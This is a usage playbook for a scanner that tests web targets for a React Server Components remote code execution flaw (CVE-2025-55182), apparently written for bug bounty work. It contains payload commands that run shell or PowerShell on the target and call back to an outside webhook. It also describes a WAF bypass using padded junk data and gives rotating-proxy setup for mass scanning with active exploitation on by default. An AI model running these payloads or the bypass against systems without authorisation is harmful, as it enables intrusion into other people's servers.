# React2Shell Scanner Playbook v2.22

**Version:** v2.22 | **Updated:** December 8, 2025

Comprehensive scanner for CVE-2025-55182 (React Server Components RCE). Includes active RCE payload testing, OS fingerprinting, WAF bypass, and callback verification.

---

## Table of Contents

1. [What's New](#whats-new-in-v219)
2. [Prerequisites](#prerequisites)
3. [Initial Setup](#initial-setup)
4. [Running Scans](#running-scans)
5. [Understanding Scan Modes](#understanding-scan-modes)
6. [Advanced Features](#advanced-features)
7. [Results & Reporting](#results--reporting)
8. [Troubleshooting](#troubleshooting)
9. [Command Reference](#command-reference)
10. [References](#references)

---

## What's New in v2.19+

The scanner now includes **aggressive RCE payload testing by default**:

| Feature | Description |
|---------|-------------|
| **Multiple payloads** | Assetnote math calc, lachlan2k POCs, PowerShell |
| **OS fingerprinting** | Auto-detects Windows/Linux, uses appropriate payloads |
| **WAF bypass** | 128KB junk data prepending to evade inspection |
| **Stop-on-RCE** | Scanning stops immediately when RCE confirmed |
| **Callback verification** | Webhook support for definitive proof |
| **Reproduction steps** | Full instructions for bug bounty analysts |

---

## Prerequisites

Before starting, ensure you have:

- **Linux VPS** (Ubuntu/Debian recommended)
- **Proxy service** account ([Webshare.io](https://proxy.webshare.io/) recommended)
- **Optional:** NVD API key ([Request here](https://nvd.nist.gov/developers/request-an-api-key))
- **Optional:** Webhook.site URL for callback verification

---

## Initial Setup

### Step 1: Install Dependencies

```bash
# Update system
sudo apt update

# Install Python 3.8+ and pip
sudo apt install python3 python3-pip python3-venv -y

# Install Go 1.24+
sudo rm -rf /usr/local/go
cd /tmp
wget https://go.dev/dl/go1.24.11.linux-amd64.tar.gz
sudo tar -C /usr/local -xzf go1.24.11.linux-amd64.tar.gz
rm go1.24.11.linux-amd64.tar.gz

# Update PATH
echo 'export PATH=$PATH:/usr/local/go/bin:~/go/bin' >> ~/.bashrc
source ~/.bashrc

# Install Go tools
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest
go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest

# Install jq and screen
sudo apt install jq screen git -y
```

### Step 2: Setup Project

```bash
# Clone repository
git clone <your-repo-url>
cd React2Shell

# Create virtual environment
python3 -m venv venv
source venv/bin/activate

# Install dependencies
pip install -r requirements.txt

# Make scripts executable
chmod +x *.py *.sh
```

### Step 3: Configure Screen (Recommended for Long Scans)

Screen keeps scans running after disconnecting from SSH. **Highly recommended** for production scans:

**Create screen configuration file:**
```bash
cat > ~/.screenrc << 'EOF'
# Enable scrollback buffer (useful for reviewing scan output)
defscrollback 10000

# Automatically detach on hangup (keeps session alive)
autodetach on

# Enable visual bell instead of beep
vbell off
EOF
```

**Common screen commands:**
```bash
# Start new session with name
screen -S scan-session

# List all sessions
screen -ls

# Reattach to session
screen -r scan-session

# Reattach even if attached elsewhere
screen -dr scan-session

# Detach from current session: Ctrl+A, then D
```

### Step 4: Configure API Credentials

#### Proxy (REQUIRED)

Get credentials from [Webshare.io](https://proxy.webshare.io/):
1. Dashboard → Proxy List → Rotating Residential
2. Copy username and password

**Set environment variable:**
```bash
export PROXY="http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80"
```

**Make it persistent (add to ~/.bashrc):**
```bash
echo 'export PROXY="http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80"' >> ~/.bashrc
source ~/.bashrc
```

**Important:** Don't use `sudo` - it doesn't preserve environment variables.

#### NVD API Key (Optional)

The scanner automatically performs CVE correlation by searching the NVD (National Vulnerability Database) for related vulnerabilities based on detected technologies (React version, Next.js version, React Server Components).

Get free API key from [NVD](https://nvd.nist.gov/developers/request-an-api-key):

**Set environment variable:**
```bash
export NVD_API_KEY="your-api-key-here"
```

**Make it persistent (add to ~/.bashrc):**
```bash
echo 'export NVD_API_KEY="your-api-key-here"' >> ~/.bashrc
source ~/.bashrc
```

**How it works:**
- **With API key**: Scanner performs live NVD API queries for each vulnerable target, searching for CVEs related to detected React/Next.js versions and technologies. Results include CVSS scores, descriptions, and references. Higher rate limits (0.6s delay).
- **Without API key**: Uses local CVE database only (fallback mode). Lower rate limits (6s delay) if attempting API calls.

**What gets searched:**
- React version-specific CVEs (e.g., "React 19.0.0")
- Next.js version-specific CVEs (e.g., "Next.js 14.1.0")
- React Server Components vulnerabilities
- General React/Next.js security advisories

Results are saved in the enriched report file (`*_enriched.json`) with CVE details, severity ratings, and affected target counts.

#### Callback URL (Recommended for RCE Verification)

1. Go to https://webhook.site
2. Copy your unique URL
3. Set environment variable:

```bash
export CALLBACK_URL="https://webhook.site/YOUR-ID"
```

**Make it persistent:**
```bash
echo 'export CALLBACK_URL="https://webhook.site/YOUR-ID"' >> ~/.bashrc
source ~/.bashrc
```

**What to look for:** When RCE is successful, your webhook receives `GET /YOUR-ID?r=11111`. The `r=11111` proves the server executed `$((41*271))`.

---

## Running Scans

### Basic Scan Workflow

1. **Start a screen session** (recommended for long scans):
   ```bash
   screen -S scan-session
   ```

2. **Activate virtual environment**:
   ```bash
   source venv/bin/activate
   ```

3. **Create target file**:
   ```bash
   echo "target.com" > domains.txt
   # Or add multiple domains, one per line
   ```

4. **Run the scan**:
   ```bash
   # Full aggressive scan (default) - RCE payloads enabled
   # Note: CALLBACK_URL env var is automatically used if set
   ./fast_scan.sh domains.txt program-name
   ```

5. **Detach from screen** (if running long scan):
   - Press `Ctrl+A`, then `D` to detach
   - Reattach later: `screen -r scan-session`

### Scan Options

**Safe mode** (indicator-only, no RCE execution):
```bash
./fast_scan.sh domains.txt program-name --safe-mode
```

**With explicit callback URL** (overrides env var if set):
```bash
./fast_scan.sh domains.txt program-name --callback "https://webhook.site/YOUR-ID"
```

**Re-scanning with cached results** (skip expensive discovery):
```bash
# Skip subfinder + httpx, use cached React endpoints
./fast_scan.sh program-name --use-react -o program-name-scan

# Skip subfinder only
./fast_scan.sh program-name --use-subs -o program-name-scan
```

**Single target testing**:
```bash
# Create single-target file
echo "https://target.com" > single.txt

# Run aggressive scan
python3 react_scanner_proxy.py -f single.txt --proxy "$PROXY" --callback "$CALLBACK_URL" -o result.json
```

### Checking Results

```bash
# View all RCE confirmed targets
cat program-name-scan/program-name_results.json | jq '.[] | select(.rce_confirmed == true)'

# Get key details
cat program-name-scan/program-name_results.json | jq '.[] | select(.rce_confirmed == true) | {url, payload: .rce_test.payload_used, endpoint: .rce_test.successful_endpoint}'
```

**Important Notes:**
- If `CALLBACK_URL` is set as an environment variable (from Initial Setup), aggressive mode will **automatically use it** for RCE verification. No need to specify `--callback` unless you want to override it.
- Always use screen for long scans - detach (Ctrl+A, then D) so scans continue even if your SSH connection drops.

---

## Understanding Scan Modes

### Aggressive Mode (Default)

Sends RCE payloads to confirm vulnerability:

```bash
./fast_scan.sh domains.txt program-name
```

**Automatic Callback Usage:** If `CALLBACK_URL` is set as an environment variable (configured in Initial Setup), aggressive mode will **automatically use it** for RCE verification. You don't need to specify `--callback` unless you want to override the environment variable.

**What it does:**
1. OS fingerprints target (Windows/Linux)
2. Sends appropriate payloads (Unix shell / PowerShell)
3. Checks for RCE confirmation (X-Action-Redirect header, response body, callback if configured)
4. If RCE confirmed → stops scanning, reports immediately
5. If not confirmed → continues with indicator-based detection

**Output on RCE confirmation:**
```
================================================================================
[!!! RCE CONFIRMED !!!] https://target.com
================================================================================

  TARGET DETAILS:
  ---------------
  URL: https://target.com
  Payload: unix_shell
  Endpoint: /_next/rsc
  OS Detected: linux
  Verification Method: x-action-redirect

  REQUEST DETAILS:
  ----------------
  Method: POST
  Full URL: https://target.com/_next/rsc
  Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

  Headers Sent:
    Content-Type: multipart/form-data; boundary=...
    Next-Action: x
    Accept: */*

  CURL COMMAND (for reproduction):
  ---------------------------------
  curl -X POST 'https://target.com/_next/rsc' \
    -H 'Content-Type: multipart/form-data; boundary=...' \
    -H 'Next-Action: x' \
    --data-raw '...'

================================================================================
[SCANNING STOPPED] - Target confirmed vulnerable
================================================================================

[!] Full reproduction steps saved to results JSON
[!] See 'reproduction_steps' field for bug bounty report
```

### Safe Mode (Indicator-Only)

No code execution, just detects indicators:

```bash
./fast_scan.sh domains.txt program-name --safe-mode
```

**What it checks:**
- React/Next.js version detection
- RSC endpoint discovery
- Flight protocol markers
- Server Actions detection
- WAF protection
- Package.json exposure

---

## Advanced Features

### Payload Variants

The scanner tries multiple payload variants based on OS:

| Payload | OS | Command |
|---------|-----|---------|
| `unix_shell` | Linux | `sh -c "result=$((41*271)); curl -s <callback>?r=$result"` |
| `windows_powershell` | Windows | `powershell -c "$r=41*271; Invoke-WebRequest -Uri '<callback>?r=$r'"` |
| `lachlan_simple` | Both | Flight protocol exploitation via Function constructor |
| `webpack_gadget` | Both | Webpack-specific gadget chain |

**Verification:** All payloads calculate `41 * 271 = 11111`. This result appears in:
- `X-Action-Redirect` header
- Response body
- Callback URL parameter (`?r=11111`)

### WAF Bypass

If initial payload is blocked (403), scanner automatically tries WAF bypass:

```
[Original payload] → 403 Blocked
[128KB junk + payload] → Success (WAF inspection buffer exceeded)
```

The junk data consists of random alphanumeric characters prepended to the payload body.

### Callback Verification

For definitive RCE proof, use a callback URL. See [Initial Setup - Step 4](#step-4-configure-api-credentials) for setup instructions.

### CVE Correlation (Automatic)

The scanner automatically correlates scan findings with known CVEs from the NVD (National Vulnerability Database). This feature is **enabled by default** and runs after vulnerabilities are detected.

**How it works:**
1. After detecting vulnerabilities, the scanner analyzes detected technologies (React version, Next.js version, RSC endpoints)
2. Queries NVD API (if `NVD_API_KEY` is set) or uses local CVE database
3. Searches for related CVEs based on:
   - Detected React version (e.g., "React 19.0.0")
   - Detected Next.js version (e.g., "Next.js 14.1.0")
   - React Server Components indicators
   - General React/Next.js security advisories
4. Returns CVE details including:
   - CVE ID and description
   - CVSS severity scores
   - Published dates
   - Reference links

**Output:**
- Console output shows related CVEs found with severity ratings
- Enriched report file (`*_enriched.json`) contains full CVE details
- CVE summary with affected target counts

**Example output:**
```
CVE CORRELATION
============================================================
[+] Using NVD API key for enhanced lookups

Related CVEs Found: 3
  [CRITICAL] CVE-2025-55182 - 5 target(s)
       React Server Components RCE via malicious RSC payload...
  [HIGH] CVE-2024-34350 - 3 target(s)
       Next.js Server Actions redirect bypass...
```

**Note:** CVE correlation can be disabled with `--no-correlate` flag, but it's recommended to keep it enabled for comprehensive vulnerability assessment.

---

## Results & Reporting

### Output Files

All files in `{program}-scan/` folder:

| File | Description |
|------|-------------|
| `{program}_subs.txt` | Discovered subdomains |
| `{program}_httpx.json` | Tech detection results |
| `{program}_react.txt` | Filtered React/Next.js URLs |
| `{program}_results.json` | **Main results with RCE confirmation** |
| `{program}_cve_enriched.json` | **CVE-enriched results with NVD search data** (includes related CVEs, CVSS scores, references) |
| `{program}_reports/` | Bug bounty reports |

### Results JSON Structure

```json
{
  "url": "https://target.com",
  "rce_confirmed": true,
  "confidence": "critical",
  "confidence_score": 100,
  "rce_test": {
    "rce_confirmed": true,
    "payload_used": "unix_shell",
    "successful_endpoint": "/_next/rsc",
    "os_detected": {"os": "linux", "confidence": "high"}
  },
  "request_details": {
    "method": "POST",
    "url": "https://target.com/_next/rsc",
    "headers": {...},
    "body": "...",
    "response_status": 200
  },
  "curl_command": "curl -X POST ...",
  "reproduction_steps": "... (full analyst guide) ..."
}
```

### Bug Bounty Reporting

#### For RCE Confirmed Findings

The `reproduction_steps` field in results JSON contains a complete analyst guide:

1. **Vulnerability explanation** - CVE-2025-55182, affected versions
2. **Callback setup** - webhook.site instructions
3. **Request details** - headers, payload, expected result
4. **Curl command** - ready to copy/paste
5. **Verification methods** - what to look for
6. **Impact statement** - CVSS 10.0, attack scenarios
7. **Remediation** - upgrade instructions

#### Evidence to Collect

1. Screenshot of RCE confirmation output
2. Screenshot of webhook.site showing callback
3. The curl command from results
4. Response headers (especially `X-Action-Redirect`)

---

## Troubleshooting

### "PROXY not set" error
```bash
export PROXY="http://user:pass@p.webshare.io:80"
# Don't use sudo - it doesn't preserve env vars
```

### SSL/Certificate errors
```bash
# For internal domains with custom CA
./fast_scan.sh domains.txt name --ca-cert /path/to/ca.pem
```

### Scan running slow
```bash
# Reduce threads
./fast_scan.sh domains.txt name -t 20

# Skip CVE correlation
./fast_scan.sh domains.txt name --no-correlate
```

### RCE not confirming but indicators found
- Target may have patched version
- WAF may be blocking (try manually with WAF bypass)
- Verify callback URL is set correctly if using callback verification

---

## Command Reference

### fast_scan.sh

```
Usage: ./fast_scan.sh DOMAINS_FILE OUTPUT_PREFIX [OPTIONS]

Options:
  -p, --proxy URL       Proxy URL (or set PROXY env var)
  -t, --threads N       Number of threads (default: 50)
  -o, --output DIR      Output directory
  -d, --depth N         Subdomain depth (1-5)
  -l, --log             Enable logging
  --ca-cert FILE        Custom CA certificate
  --no-correlate        Disable CVE correlation

Aggressive Mode Options (v2.22):
  --callback URL        Webhook for RCE verification (or set CALLBACK_URL env var)
  --safe-mode           Indicator-only (no RCE testing)
  --no-payload-test     Disable RCE payloads
  --no-waf-bypass       Disable WAF bypass

Cache Options:
  --use-react [FILE]    Skip discovery, use cached React endpoints
  --use-subs [FILE]     Skip subfinder, use cached subdomains
```

### react_scanner_proxy.py

```
Usage: python3 react_scanner_proxy.py -f TARGETS [OPTIONS]

Required:
  -f, --file FILE       Target URLs file

Options:
  --proxy URL           Proxy URL
  -o, --output FILE      Output JSON file
  -v, --verbose         Verbose output
  -t, --threads N       Threads (default: 5)
  --timeout N           Timeout seconds (default: 20)

Aggressive Mode (default ON):
  --callback URL        Webhook for RCE verification (or CALLBACK_URL env)
  --safe-mode           Disable all active testing
  --no-payload-test     Disable RCE payloads only
  --no-waf-bypass       Disable WAF bypass only
  --no-cve-correlation  Disable CVE correlation
```

---

## References

- [React Security Advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [CVE-2025-55182](https://nvd.nist.gov/vuln/detail/CVE-2025-55182)
- [Assetnote Scanner](https://github.com/assetnote/react2shell-scanner)
- [lachlan2k POCs](https://github.com/lachlan2k/React2Shell-CVE-2025-55182-original-poc)

---

**Remember:** The goal is to prove the vulnerability exists safely. Math calculations (41*271=11111) and callback verification are sufficient evidence. Never cause actual harm.
